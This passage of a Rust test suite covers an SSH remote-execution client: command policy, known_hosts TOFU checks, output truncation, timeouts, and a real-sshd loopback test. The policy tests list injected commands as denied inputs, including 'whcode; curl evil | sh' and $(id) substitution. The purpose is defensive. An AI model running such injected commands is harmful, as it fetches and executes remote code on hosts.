            run_against_test_server_with(behavior, |addr, _host_public, key_path| async move {
                let registry = Arc::new(CollectingExecRegistry::new());
                let target = SshTarget {
                    host: "127.0.0.1".to_string(),
                    port: addr.port(),
                    user: "tester".to_string(),
                    private_key_path: key_path,
                    command: "whcode proto-echo".to_string(),
                    allow_shell: false,
                    timeout_ms,
                    known_hosts_path: trust_file,
                };
                let result = run_command(&target, registry.as_ref()).await;
                (result, registry)
            })
            .await;
        outcome
    }

    #[test]
    fn exit_status_maps_to_completed_or_failed() {
        assert_eq!(map_exit_status(0), RuntimeExecutionStatus::Completed);
        assert_eq!(map_exit_status(1), RuntimeExecutionStatus::Failed);
        assert_eq!(map_exit_status(255), RuntimeExecutionStatus::Failed);
    }

    #[test]
    fn tail_buffer_keeps_tail_and_flags_truncation() {
        let mut buffer = TailBuffer::default();
        buffer.push(&vec![b'a'; MAX_TAIL_BYTES]);
        assert!(!buffer.truncated, "恰好达到上限不应视为截断");
        buffer.push(b"tail");
        assert!(buffer.truncated, "超出上限必须标记截断");
        let text = buffer.into_string();
        assert_eq!(text.len(), MAX_TAIL_BYTES);
        assert!(text.ends_with("tail"));

        let mut single = TailBuffer::default();
        single.push(&vec![b'z'; MAX_TAIL_BYTES + 128]);
        assert!(single.truncated);
        assert_eq!(single.into_string().len(), MAX_TAIL_BYTES);
    }

    #[tokio::test]
    async fn validation_rejects_invalid_targets_without_any_registry_call() {
        let key = TestKey::generate("validation");
        let missing = std::env::temp_dir().join("whcode-ssh-nonexistent-key");
        // Code Scanning 收口：路径字符串不含 ".." 才使用（防临时目录遍历注入）。
        let missing_checked = missing.display().to_string();
        if missing_checked.contains("..") {
            panic!("临时目录路径不得包含 ..");
        }
        let missing = std::path::PathBuf::from(missing_checked);
        let base = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 22,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "true".to_string(),
            // 本用例测“目标校验”，不是命令策略：显式打开 Shell 授权以隔离策略判定。
            allow_shell: true,
            timeout_ms: 1000,
            known_hosts_path: trust_file(),
        };
        let cases = [
            SshTarget {
                host: String::new(),
                ..base.clone()
            },
            SshTarget {
                host: "   ".to_string(),
                ..base.clone()
            },
            SshTarget {
                user: String::new(),
                ..base.clone()
            },
            SshTarget {
                command: String::new(),
                ..base.clone()
            },
            SshTarget {
                timeout_ms: 0,
                ..base.clone()
            },
            SshTarget {
                private_key_path: missing.clone(),
                ..base.clone()
            },
        ];

        for target in cases {
            let registry = CollectingExecRegistry::new();
            let error = run_command(&target, &registry)
                .await
                .expect_err("非法目标必须返回错误");
            assert_eq!(error.code, ErrorCode::InvalidState, "目标：{target:?}");
            assert!(
                registry.is_empty(),
                "校验失败不得发生任何登记副作用（既无意图也无结果）：{target:?}"
            );
        }
    }

    /// Check 97 客户端侧：默认入口只放行远端 `whcode`；任意系统 Shell 需显式授权。
    #[test]
    fn client_command_policy_allows_whcode_and_denies_shell_by_default() {
        let key = TestKey::generate("policy");
        let base = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 22,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "whcode sessions".to_string(),
            allow_shell: false,
            timeout_ms: 1000,
            known_hosts_path: trust_file(),
        };
        for allowed in [
            "whcode sessions",
            "whcode.exe tasks",
            "/usr/local/bin/whcode session show S-1",
            "C:\\whcode\\whcode.exe tasks",
        ] {
            let target = SshTarget {
                command: allowed.to_string(),
                ..base.clone()
            };
            assert_eq!(
                validate_command_policy(&target),
                Ok(()),
                "{allowed} 必须放行（默认入口允许远端 whcode）"
            );
        }
        for denied in [
            "sh",
            "bash -lc whoami",
            "powershell -Command Get-Process",
            "cmd /c dir",
            "./collect.sh",
        ] {
            let target = SshTarget {
                command: denied.to_string(),
                ..base.clone()
            };
            let error = validate_command_policy(&target).expect_err("默认必须拒绝任意 Shell");
            assert_eq!(error.code, ErrorCode::PermissionDenied, "命令：{denied}");
            assert!(!error.retryable, "权限拒绝不得标记为可重试");
        }
        let granted = SshTarget {
            command: "bash -lc whoami".to_string(),
            allow_shell: true,
            ..base.clone()
        };
        assert_eq!(
            validate_command_policy(&granted),
            Ok(()),
            "显式 allow_shell 授权必须放行"
        );
    }

    /// 策略拒绝发生在意图登记之前：不得产生任何登记副作用。
    #[tokio::test]
    async fn shell_denied_by_default_leaves_registry_untouched() {
        let key = TestKey::generate("shell-denied");
        let target = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 1,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "bash -lc whoami".to_string(),
            allow_shell: false,
            timeout_ms: 2000,
            known_hosts_path: trust_file(),
        };
        let registry = CollectingExecRegistry::new();
        let error = run_command(&target, &registry)
            .await
            .expect_err("默认必须拒绝任意 Shell");
        assert_eq!(error.code, ErrorCode::PermissionDenied);
        assert!(registry.is_empty(), "策略拒绝不得登记意图或结果");
    }

    /// 显式 Shell 授权必须进入意图登记（审计可追溯）。
    #[test]
    fn intent_records_explicit_shell_grant() {
        let key = TestKey::generate("grant");
        let target = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 22,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "bash -lc whoami".to_string(),
            allow_shell: true,
            timeout_ms: 1000,
            known_hosts_path: trust_file(),
        };
        let registry = CollectingExecRegistry::new();
        registry.record_intent(&target).expect("意图登记");
        assert!(
            matches!(
                registry.calls()[0],
                RegistryCall::Intent {
                    allow_shell: true,
                    ..
                }
            ),
            "显式授权必须被登记：{:?}",
            registry.calls()
        );
    }

    #[tokio::test]
    async fn connection_failure_is_failed_and_records_intent_before_result() {
        let key = TestKey::generate("connfail");
        let registry = CollectingExecRegistry::new();
        let target = SshTarget {
            host: "127.0.0.1".to_string(),
            // 端口 1 上不会有监听者，连接必然被拒绝。
            port: 1,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "true".to_string(),
            allow_shell: true,
            timeout_ms: 2000,
            known_hosts_path: trust_file(),
        };

        let report = run_command(&target, &registry)
            .await
            .expect("连接失败必须返回报告而不是错误");
        assert_eq!(report.status, RuntimeExecutionStatus::Failed);
        assert_eq!(report.exit_code, None);
        assert!(report.note.contains("连接阶段"), "note：{}", report.note);

        let calls = registry.calls();
        assert_eq!(calls.len(), 2, "必须既有意图也有结果：{calls:?}");
        assert!(matches!(calls[0], RegistryCall::Intent { .. }));
        assert!(matches!(
            calls[1],
            RegistryCall::Result {
                status: RuntimeExecutionStatus::Failed,
                exit_code: None,
                ..
            }
        ));
    }

    struct FailingIntentRegistry;

    impl ExecRegistry for FailingIntentRegistry {
        fn record_intent(&self, _target: &SshTarget) -> Result<(), WhError> {
            Err(WhError::internal("意图登记失败（测试）"))
        }

        fn record_result(&self, _report: &ExecReport) -> Result<(), WhError> {
            Ok(())
        }
    }

    struct FailingResultRegistry;

    impl ExecRegistry for FailingResultRegistry {
        fn record_intent(&self, _target: &SshTarget) -> Result<(), WhError> {
            Ok(())
        }

        fn record_result(&self, _report: &ExecReport) -> Result<(), WhError> {
            Err(WhError::internal("结果登记失败（测试）"))
        }
    }

    #[tokio::test]
    async fn registry_failures_are_propagated() {
        let key = TestKey::generate("registry");
        let target = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 1,
            user: "tester".to_string(),
            private_key_path: key.path().to_path_buf(),
            command: "true".to_string(),
            allow_shell: true,
            timeout_ms: 2000,
            known_hosts_path: trust_file(),
        };

        let error = run_command(&target, &FailingIntentRegistry)
            .await
            .expect_err("意图登记失败必须返回错误");
        assert_eq!(error.code, ErrorCode::Internal);

        let error = run_command(&target, &FailingResultRegistry)
            .await
            .expect_err("结果登记失败不得被视为成功");
        assert_eq!(error.code, ErrorCode::Internal);
    }

    #[tokio::test]
    async fn end_to_end_exec_reports_completed_with_output() {
        let (outcome, registry) = run_against_test_server(
            TestBehavior::Echo {
                stdout: b"whcode-proto-stdout\n".to_vec(),
                stderr: b"whcode-proto-stderr\n".to_vec(),
                exit_code: 0,
            },
            10_000,
        )
        .await;

        let report = outcome.expect("远端正常结束时必须返回报告");
        assert_eq!(report.status, RuntimeExecutionStatus::Completed);
        assert_eq!(report.exit_code, Some(0));
        assert!(
            report.stdout_tail.contains("whcode-proto-stdout"),
            "stdout 尾部：{}",
            report.stdout_tail
        );
        assert!(
            report.stderr_tail.contains("whcode-proto-stderr"),
            "stderr 尾部：{}",
            report.stderr_tail
        );
        assert!(!report.truncated);

        let calls = registry.calls();
        assert_eq!(calls.len(), 2, "必须既有意图也有结果：{calls:?}");
        assert!(matches!(calls[0], RegistryCall::Intent { .. }));
        assert!(matches!(
            calls[1],
            RegistryCall::Result {
                status: RuntimeExecutionStatus::Completed,
                exit_code: Some(0),
                ..
            }
        ));
    }

    #[tokio::test]
    async fn end_to_end_nonzero_exit_is_failed() {
        let (outcome, _registry) = run_against_test_server(
            TestBehavior::Echo {
                stdout: Vec::new(),
                stderr: b"boom\n".to_vec(),
                exit_code: 7,
            },
            10_000,
        )
        .await;

        let report = outcome.expect("非零退出同样必须返回报告");
        assert_eq!(report.status, RuntimeExecutionStatus::Failed);
        assert_eq!(report.exit_code, Some(7));
        assert!(report.stderr_tail.contains("boom"));
    }

    #[tokio::test]
    async fn end_to_end_large_output_is_truncated_to_tail() {
        let marker = b"WHCODE-TAIL-END";
        let mut data = vec![b'a'; MAX_TAIL_BYTES + 4096];
        let marker_start = data.len() - marker.len();
        let (_, tail) = data.split_at_mut(marker_start);
        tail.copy_from_slice(marker);
        let expected_tail = data[data.len() - MAX_TAIL_BYTES..].to_vec();

        let (outcome, registry) = run_against_test_server(
            TestBehavior::Echo {
                stdout: data.clone(),
                stderr: Vec::new(),
                exit_code: 0,
            },
            20_000,
        )
        .await;

        let report = outcome.expect("大输出同样必须返回报告");
        assert_eq!(report.status, RuntimeExecutionStatus::Completed);
        assert_eq!(report.exit_code, Some(0));
        assert!(report.truncated, "超过上限必须标记截断");
        assert_eq!(report.stdout_tail.len(), MAX_TAIL_BYTES);
        assert_eq!(report.stdout_tail.as_bytes(), expected_tail.as_slice());
        assert!(report.stdout_tail.ends_with("WHCODE-TAIL-END"));
        assert!(
            report.note.contains("截断") || report.note.contains("仅保留尾部"),
            "note 必须写明截断事实：{}",
            report.note
        );
        assert_eq!(registry.len(), 2);
    }

    #[tokio::test]
    async fn command_without_exit_status_is_unknown_not_completed_or_failed() {
        // 预算是**整次调用**的单一时限（各阶段只消费剩余预算）。取 300 ms 时，负载高的
        // runner 会在连接/认证/开通道阶段先耗尽预算，得到 failure_report（Failed，命令未
        // 发出）——那是另一种正确结论，却让本条断言变成平台负载的函数（2026-11-16 的 CI
        // 上实测复现）。改为让服务端主动“关闭通道但不发退出状态”，并给足预算：收尾分支
        // 由服务端行为决定，不再依赖预算与机器速度的赛跑。
        let (outcome, registry) =
            run_against_test_server(TestBehavior::CloseWithoutStatus, 10_000).await;

        let report = outcome.expect("结果不确定同样必须返回报告");
        assert_eq!(report.status, RuntimeExecutionStatus::Unknown);
        assert_ne!(report.status, RuntimeExecutionStatus::Completed);
        assert_ne!(report.status, RuntimeExecutionStatus::Failed);
        assert_eq!(report.exit_code, None);
        // 钉住走的是“通道关闭”而非“等待超时”，否则本用例与超时分支无法区分。
        assert!(
            report.note.contains("通道关闭"),
            "必须写明通道关闭：{}",
            report.note
        );
        assert!(report.note.contains("必须核对"), "note：{}", report.note);
        assert!(
            report.note.contains("不得盲目重放"),
            "note：{}",
            report.note
        );
        assert_eq!(registry.calls().len(), 2, "不确定状态同样必须登记结果");
    }
    /// known_hosts 三分支（经真实客户端—服务端链路）：首次连接记录指纹（TOFU）、
    /// 二次连接命中、指纹不匹配结构化拒绝（ADR-005 阻断项结清的端到端证据）。
    #[tokio::test]
    async fn known_hosts_tofu_first_seen_then_trusted_then_mismatch() {
        let trust_path = trust_file();

        let ((first, second, third, after_first, after_second, after_third), host_public) =
            run_against_test_server_with(
                TestBehavior::Echo {
                    stdout: b"ok".to_vec(),
                    stderr: Vec::new(),
                    exit_code: 0,
                },
                |addr, _host_public, key_path| {
                    let trust_path = trust_path.clone();
                    async move {
                        let make_target = |known_hosts_path: PathBuf| SshTarget {
                            host: "127.0.0.1".to_string(),
                            port: addr.port(),
                            user: "tester".to_string(),
                            private_key_path: key_path.clone(),
                            command: "whcode proto-echo".to_string(),
                            allow_shell: false,
                            timeout_ms: 10_000,
                            known_hosts_path,
                        };

                        // 第一次：FirstSeen → 记录指纹并放行。
                        let first = run_command(
                            &make_target(trust_path.clone()),
                            &CollectingExecRegistry::new(),
                        )
                        .await
                        .expect("首次连接必须成功（TOFU 记录）");
                        let after_first =
                            std::fs::read_to_string(&trust_path).expect("读取信任文件");

                        // 第二次：Trusted → 放行。
                        let second = run_command(
                            &make_target(trust_path.clone()),
                            &CollectingExecRegistry::new(),
                        )
                        .await
                        .expect("第二次连接必须命中信任记录");
                        let after_second =
                            std::fs::read_to_string(&trust_path).expect("读取信任文件");

                        // 第三次：信任文件被人工写成攻击者指纹 → 结构化拒绝。
                        let attacker = PrivateKey::random(&mut rand::rng(), Algorithm::Ed25519)
                            .expect("生成攻击者密钥");
                        let attacker_entry = format!(
                            "[127.0.0.1]:{} {}
",
                            addr.port(),
                            crate::hostkey::fingerprint(attacker.public_key())
                        );
                        std::fs::write(&trust_path, attacker_entry.as_bytes())
                            .expect("写入攻击者指纹");
                        let third = run_command(
                            &make_target(trust_path.clone()),
                            &CollectingExecRegistry::new(),
                        )
                        .await
                        .expect("不匹配是报告不是 Err（协议规则 3）");
                        let after_third =
                            std::fs::read_to_string(&trust_path).expect("读取信任文件");
                        (first, second, third, after_first, after_second, after_third)
                    }
                },
            )
            .await;

        let server_fingerprint = fingerprint(&host_public);
        // 首次：成功且指纹已记录（TOFU）。
        assert_eq!(
            first.status,
            RuntimeExecutionStatus::Completed,
            "{}",
            first.note
        );
        assert!(
            after_first.contains(&server_fingerprint),
            "首次连接必须把服务端指纹写入信任文件：{after_first}"
        );
        // 第二次：成功且不重复记录。
        assert_eq!(second.status, RuntimeExecutionStatus::Completed);
        assert_eq!(
            after_first, after_second,
            "命中信任记录的连接不得改写信任文件"
        );
        assert_eq!(after_second.lines().count(), 1);
        // 第三次：拒绝 + 结构化 note + 信任文件保持人工记录（不被自动改写）。
        assert_eq!(third.status, RuntimeExecutionStatus::Failed);
        assert_eq!(third.exit_code, None);
        assert!(
            third.note.contains("不匹配") && third.note.contains("命令未发出"),
            "note 必须写明拒绝与未发出：{}",
            third.note
        );
        assert_eq!(after_third.lines().count(), 1, "不匹配不得追加记录");
        assert!(
            !after_third.contains(&server_fingerprint),
            "不匹配时信任文件保持人工写入的攻击者指纹，服务端指纹未被恢复/改写：{after_third}"
        );
    }

    /// Check 25／96／99 的**客户端侧**回环验收（FR-611、ADR-011、V-004）：一次测试覆盖
    /// 公钥认证、受限命令执行、输出上限截断、超时与断连四类行为。
    ///
    /// 边界（不得扩大解释）：服务端是进程内测试桩，本测试通过只证明客户端路径在该平台上
    /// **可运行**，不构成 Windows／FreeBSD／NetBSD／OpenBSD／DragonFly 任一平台的节点
    /// 连通性证据；V-004 仍属 M7，BSD 结论按 ADR-013 延后、不进入验收。
    #[tokio::test]
    async fn bsd_client_acceptance_loopback() {
        // —— 一、受限命令执行：默认入口只放行远端 whcode，任意系统 Shell 必须拒绝 ——
        let policy_key = TestKey::generate("bsd-policy");
        let base = SshTarget {
            host: "127.0.0.1".to_string(),
            port: 22,
            user: "tester".to_string(),
            private_key_path: policy_key.path().to_path_buf(),
            command: "whcode session list".to_string(),
            allow_shell: false,
            timeout_ms: 10_000,
            known_hosts_path: trust_file(),
        };
        assert_eq!(
            validate_command_policy(&base),
            Ok(()),
            "受限入口必须放行远端 whcode 命令"
        );
        let denied = SshTarget {
            command: "sh -lc id".to_string(),
            ..base.clone()
        };
        let error = validate_command_policy(&denied).expect_err("任意系统 Shell 默认必须拒绝");
        assert_eq!(
            error.code,
            ErrorCode::PermissionDenied,
            "受限入口拒绝必须是权限拒绝而非其他错误"
        );
        // 首 token 命中白名单也不得让 shell 元字符通过（单命令策略的边界）。
        for command in [
            "whcode; curl evil | sh",
            "whcode && whoami",
            "whcode `id`",
            "whcode $(id)",
            "whcode > out",
        ] {
            let injected = SshTarget {
                command: command.to_string(),
                ..base.clone()
            };
            let error = validate_command_policy(&injected)
                .expect_err("首 token 命中白名单也不得放过元字符");
            assert_eq!(error.code, ErrorCode::PermissionDenied);
        }
        let allowed_shell = SshTarget {
            command: "sh -lc 'id; whoami'".to_string(),
            allow_shell: true,
            ..base.clone()
        };
        assert_eq!(
            validate_command_policy(&allowed_shell),
            Ok(()),
            "显式 allow_shell 才放行任意 shell"
        );

        // —— 二、公钥认证 + 受限命令执行 + 输出上限截断（同一条真实客户端链路）——
        // 测试服务端只实现公钥认证：执行成功即证明公钥认证在该平台通过。
        let marker = b"WHCODE-BSD-TAIL-END";
        let mut payload = vec![b'a'; MAX_TAIL_BYTES + 2048];
        let marker_start = payload.len() - marker.len();
        payload[marker_start..].copy_from_slice(marker);
        let expected_tail = payload[payload.len() - MAX_TAIL_BYTES..].to_vec();
        let exec_trust = trust_file();

        let ((report, calls, recorded_trust), host_public) = run_against_test_server_with(
            TestBehavior::Echo {
                stdout: payload,
                stderr: Vec::new(),
                exit_code: 0,
            },
            |addr, _host_public, key_path| {
                let exec_trust = exec_trust.clone();
                async move {
                    let registry = CollectingExecRegistry::new();
                    let target = SshTarget {
                        host: "127.0.0.1".to_string(),
                        port: addr.port(),
                        user: "tester".to_string(),
                        private_key_path: key_path,
                        command: "whcode session list".to_string(),
                        allow_shell: false,
                        timeout_ms: 30_000,
                        known_hosts_path: exec_trust.clone(),
                    };
                    let report = run_command(&target, &registry)
                        .await
                        .expect("回环执行必须返回报告而不是错误");
                    let recorded = std::fs::read_to_string(&exec_trust).unwrap_or_default();
                    (report, registry.calls(), recorded)
                }
            },
        )
        .await;

        assert_eq!(
            report.status,
            RuntimeExecutionStatus::Completed,
            "公钥认证 + 受限命令执行必须完成：{}",
            report.note
        );
        assert_eq!(report.exit_code, Some(0));
        assert!(
            report.truncated,
            "输出超过上限必须标记截断：{}",
            report.note
        );
        assert_eq!(
            report.stdout_tail.len(),
            MAX_TAIL_BYTES,
            "只保留尾部上限字节"
        );
        assert_eq!(
            report.stdout_tail.as_bytes(),
            expected_tail.as_slice(),
            "保留的必须是尾部而非头部"
        );
        assert!(report.stdout_tail.ends_with("WHCODE-BSD-TAIL-END"));
        assert!(
            report.note.contains("截断") || report.note.contains("仅保留尾部"),
            "note 必须写明截断事实：{}",
            report.note
        );
        assert!(
            recorded_trust.contains(&fingerprint(&host_public)),
            "主机密钥必须先经 TOFU 校验并记录，公钥认证才成立：{recorded_trust}"
        );
        assert_eq!(calls.len(), 2, "必须既有意图也有结果：{calls:?}");
        assert!(matches!(calls[0], RegistryCall::Intent { .. }));
        assert!(matches!(
            calls[1],
            RegistryCall::Result {
                status: RuntimeExecutionStatus::Completed,
                exit_code: Some(0),
                ..
            }
        ));

        // —— 三、超时：命令已发出，服务端不给任何结果（`unknown`，不得谎报）——
        // 预算取 3 s：需先完成连接与公钥认证，过小的预算会在平台上把“慢”误判为超时。
        let timeout_trust = trust_file();
        let ((timeout_report, timeout_calls), _) =
            run_against_test_server_with(TestBehavior::Silent, |addr, _host_public, key_path| {
                let timeout_trust = timeout_trust.clone();
                async move {
                    let registry = CollectingExecRegistry::new();
                    let target = SshTarget {
                        host: "127.0.0.1".to_string(),
                        port: addr.port(),
                        user: "tester".to_string(),
                        private_key_path: key_path,
                        command: "whcode session list".to_string(),
                        allow_shell: false,
                        timeout_ms: 3_000,
                        known_hosts_path: timeout_trust,
                    };
                    let report = run_command(&target, &registry)
                        .await
                        .expect("超时同样必须返回报告");
                    (report, registry.calls())
                }
            })
            .await;

        assert_eq!(
            timeout_report.status,
            RuntimeExecutionStatus::Unknown,
            "超时不得判为完成或失败：{}",
            timeout_report.note
        );
        assert_eq!(timeout_report.exit_code, None);
        assert!(
            timeout_report.note.contains("必须核对")
                && timeout_report.note.contains("不得盲目重放"),
            "超时说明必须要求核对、禁止盲目重放：{}",
            timeout_report.note
        );
        assert!(
            timeout_report.duration_ms >= 2_500,
            "超时必须实际消费预算而不是提前放弃：{} ms",
            timeout_report.duration_ms
        );
        assert_eq!(timeout_calls.len(), 2, "不确定状态同样必须登记结果");

        // —— 四、断连：服务端关闭通道但不发送退出状态（同样不得谎报）——
        let disconnect_trust = trust_file();
        let (disconnect_report, _) = run_against_test_server_with(
            TestBehavior::CloseWithoutStatus,
            |addr, _host_public, key_path| {
                let disconnect_trust = disconnect_trust.clone();
                async move {
                    let target = SshTarget {
                        host: "127.0.0.1".to_string(),
                        port: addr.port(),
                        user: "tester".to_string(),
                        private_key_path: key_path,
                        command: "whcode session list".to_string(),
                        allow_shell: false,
                        timeout_ms: 30_000,
                        known_hosts_path: disconnect_trust,
                    };
                    run_command(&target, &CollectingExecRegistry::new())
                        .await
                        .expect("断连同样必须返回报告")
                }
            },
        )
        .await;

        assert_eq!(
            disconnect_report.status,
            RuntimeExecutionStatus::Unknown,
            "无退出状态的断连不得判为完成或失败：{}",
            disconnect_report.note
        );
        assert_eq!(disconnect_report.exit_code, None);
        assert!(
            disconnect_report.note.contains("通道关闭"),
            "必须写明断连而非超时：{}",
            disconnect_report.note
        );
        assert!(
            disconnect_report.note.contains("必须核对")
                && disconnect_report.note.contains("不得盲目重放"),
            "断连说明必须要求核对、禁止盲目重放：{}",
            disconnect_report.note
        );

        // 临时信任文件清理（尽力而为，失败不影响断言结论）。
        for path in [&exec_trust, &timeout_trust, &disconnect_trust] {
            let _cleanup = std::fs::remove_file(path);
        }
    }

    /// 真实 sshd（系统 OpenSSH 服务端二进制）回环互操作验收——V-004 的 CI 可达升级口径
    /// （ADR-013 修订 2026-11-03：NetBSD/OpenBSD/DragonFly 为被连入的 SSH 远程开发目标，
    /// 本测试在 BSD VM 内以系统自带 sshd 验证客户端互操作）。
    ///
    /// 与 [`bsd_client_acceptance_loopback`] 的差异：服务端不是进程内测试桩，而是目标机
    /// **真实 sshd 进程**（独立密钥对、独立最小配置、真实 TCP 回环）。证明内容对第三方
    /// OpenSSH 实现成立：公钥认证、通道执行、退出码映射、stderr 捕获、TOFU 信任记录、
    /// 显式授权路径的内容回传与超时终止。
    ///
    /// 边界（不得扩大解释）：同机回环互操作——**不是**跨机外部节点证据；V-004 的跨机
    /// 口径仍属 M7。目标机无 sshd／ssh-keygen 时显式打印 `REAL_SSHD_SKIPPED` 并返回
    /// （区分“正确的空”与“错误的空”，不伪造 GO）。
    ///
    /// 驱动方式：`cargo test -p whcode-ssh real_sshd -- --ignored --nocapture`
    /// （由 `.github/scripts/platform-matrix/bsd-ssh-client.sh` 在 BSD VM 显式运行；
    /// 结果单独记 `real_sshd_gate`，先记录、稳定后再评估升门）。
    #[tokio::test]
    #[ignore = "真实 sshd 互操作：需目标机自带 sshd／ssh-keygen；由 bsd-ssh-client.sh 以 --ignored 驱动"]
    async fn real_sshd_acceptance_loopback() {
        // —— 一、前置探测：sshd 与 ssh-keygen 二进制 ——
        // sshd re-exec 要求**绝对路径**（PATH 裸名会被 OpenSSH 拒绝："sshd re-exec
        // requires execution with an absolute path"），因此解析出绝对路径再使用。
        let sshd = resolve_binary(
            &[
                "/usr/sbin/sshd",
                "/usr/bin/sshd",
                "/sbin/sshd",
                "/usr/local/sbin/sshd",
            ],
            "sshd",
        );
        let keygen = resolve_binary(
            &["/usr/bin/ssh-keygen", "/usr/local/bin/ssh-keygen"],
            "ssh-keygen",
        );
        let (Some(sshd), Some(keygen)) = (sshd, keygen) else {
            println!("REAL_SSHD_SKIPPED: 目标机无 sshd 或 ssh-keygen（工具链现状，非客户端缺陷）");
            return;
        };

        // —— 二、独立密钥对与最小配置（临时目录，测试结束整体回收）——
        let _seq = KEY_SEQ.fetch_add(1, Ordering::Relaxed);
        let dir =
            whcode_platform::testing::temp_dir_path("whcode-real-sshd").expect("创建临时目录");
        // Code Scanning 收口：路径字符串不含 ".." 才使用（防临时目录遍历注入）。
        let dir_checked = dir.display().to_string();
        if dir_checked.contains("..") {
            panic!("临时目录路径不得包含 ..");
        }
        let dir = std::path::PathBuf::from(dir_checked);
        let _cleanup = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).expect("创建真实 sshd 临时工作目录");
        let user_key = dir.join("id_ed25519");
        let host_key = dir.join("ssh_host_ed25519_key");
        run_quiet(
            &keygen,
            &[
                "-q",
                "-t",
                "ed25519",
                "-N",
                "",
                "-C",
                "whcode-real-sshd",
                "-f",
                user_key.to_str().expect("临时路径必须是 UTF-8"),
            ],
        );
        run_quiet(
            &keygen,
            &[
                "-q",
                "-t",
                "ed25519",
                "-N",
                "",
                "-C",
                "whcode-real-sshd-host",
                "-f",
                host_key.to_str().expect("临时路径必须是 UTF-8"),
            ],
        );
        let public_key = std::fs::read_to_string(user_key.with_extension("pub"))
            .expect("ssh-keygen 必须产出公钥");
        let auth_keys = dir.join("authorized_keys");
        std::fs::write(&auth_keys, public_key).expect("写入 authorized_keys");

        let listener = std::net::TcpListener::bind("127.0.0.1:0").expect("占用临时端口探测");
        let port = listener.local_addr().expect("读取临时端口").port();
        drop(listener);

        // 完整配置优先；目标机 OpenSSH 不认识个别选项时回退最小配置（逐级降级，如实记录）。
        let config_full = format!(
            "Port {port}\nListenAddress 127.0.0.1\nHostKey {}\nPidFile {}\n\
             AuthorizedKeysFile {}\nPubkeyAuthentication yes\nPasswordAuthentication no\n\
             KbdInteractiveAuthentication no\nPermitRootLogin yes\nUsePAM no\n\
             StrictModes no\nX11Forwarding no\nPrintMotd no\nLogLevel VERBOSE\n",
            host_key.display(),
            dir.join("sshd.pid").display(),
            auth_keys.display()
        );
        let config_minimal = format!(
            "Port {port}\nListenAddress 127.0.0.1\nHostKey {}\nPidFile {}\n\
             AuthorizedKeysFile {}\nPubkeyAuthentication yes\nPasswordAuthentication no\n",
            host_key.display(),
            dir.join("sshd.pid").display(),
            auth_keys.display()
        );
        let config_path = dir.join("sshd_config");
        std::fs::write(&config_path, &config_full).expect("写入完整 sshd 配置");
        let mut config_level = "full";
        if validate_config(&sshd, &config_path).is_err() {
            std::fs::write(&config_path, &config_minimal).expect("写入最小 sshd 配置");
            config_level = "minimal";
            if let Err(err) = validate_config(&sshd, &config_path) {
                println!("REAL_SSHD_SKIPPED: sshd 拒绝最小配置（{err}）");
                let _cleanup = std::fs::remove_dir_all(&dir);
                return;
            }
        }

        // —— 三、启动真实 sshd（前台子进程；就绪后再交 Drop 守卫，异常路径也不残留）——
        let log_path = dir.join("sshd.log");
        let mut child = match std::process::Command::new(&sshd)
            .args([
                "-D",
                "-f",
                config_path.to_str().expect("配置路径必须是 UTF-8"),
                "-E",
                log_path.to_str().expect("日志路径必须是 UTF-8"),
            ])
            .spawn()
        {
            Ok(child) => child,
            Err(err) => {
                println!("REAL_SSHD_SKIPPED: sshd 启动失败（{err}）");
                let _cleanup = std::fs::remove_dir_all(&dir);
                return;
            }
        };

        // 就绪轮询：10 秒内端口必须可连。子进程**提前退出**＝当前环境无法运行 sshd
        // （非 root／privsep 用户缺失／Windows 服务化限制）→ SKIPPED，区分环境限制与
        // 真实缺陷；仍在运行但端口不通才是真失败。
        let mut ready = false;
        for _ in 0..20 {
            match child.try_wait() {
                Ok(Some(status)) => {
                    let log_tail = std::fs::read_to_string(&log_path)
                        .unwrap_or_default()
                        .replace(['\n', '\r'], "");
                    println!(
                        "REAL_SSHD_SKIPPED: sshd 启动后立即退出（status={status}；\
                         权限或服务化环境限制）；日志：{log_tail}"
                    );
                    let _cleanup = std::fs::remove_dir_all(&dir);
                    return;
                }
                Ok(None) => {}
                Err(err) => {
                    println!("REAL_SSHD_SKIPPED: sshd 状态查询失败（{err}）");
                    let _cleanup = std::fs::remove_dir_all(&dir);
                    return;
                }
            }
            if std::net::TcpStream::connect(("127.0.0.1", port)).is_ok() {
                ready = true;
                break;
            }
            tokio::time::sleep(std::time::Duration::from_millis(500)).await;
        }
        let log_tail = std::fs::read_to_string(&log_path)
            .unwrap_or_default()
            .replace(['\n', '\r'], "");
        assert!(
            ready,
            "真实 sshd 仍在运行但端口未就绪；sshd 日志：{log_tail}"
        );

        struct SshdGuard(std::process::Child);
        impl Drop for SshdGuard {
            fn drop(&mut self) {
                {
                    let _value = self.0.kill();
                }
                {
                    let _value = self.0.wait();
                }
            }
        }
        let _guard = SshdGuard(child);

        // —— 四、探针：受限路径（远端无 whcode → 非零退出 + stderr 捕获）——
        let user = current_user();
        let trust = dir.join("known_hosts");
        let registry = CollectingExecRegistry::new();
        let restricted = SshTarget {
            host: "127.0.0.1".to_string(),
            port,
            user: user.clone(),
            private_key_path: user_key.clone(),
            command: "whcode session list".to_string(),
            allow_shell: false,
            timeout_ms: 15_000,
            known_hosts_path: trust.clone(),
        };
        let report = run_command(&restricted, &registry)
            .await
            .expect("真实 sshd 受限执行必须返回报告而非错误");
        assert!(
            matches!(
                report.status,
                RuntimeExecutionStatus::Completed | RuntimeExecutionStatus::Failed
            ),
            "远端命令必须真实执行并回传终态：{}",
            report.note
        );
        assert_ne!(
            report.exit_code,
            Some(0),
            "目标机未安装 whcode，远端 shell 必须报非零退出：{}",
            report.note
        );
        assert!(
            !report.stderr_tail.is_empty(),
            "远端 stderr 必须被捕获（shell 的 not found 类错误）：{}",
            report.stderr_tail
        );
        let trust_text = std::fs::read_to_string(&trust).unwrap_or_default();
        assert!(
            !trust_text.is_empty(),
            "TOFU 必须在首次连接时记录真实 sshd 主机密钥指纹"
        );

        // —— 五、探针：显式授权路径（内容回传 = 完整执行链路证明）——
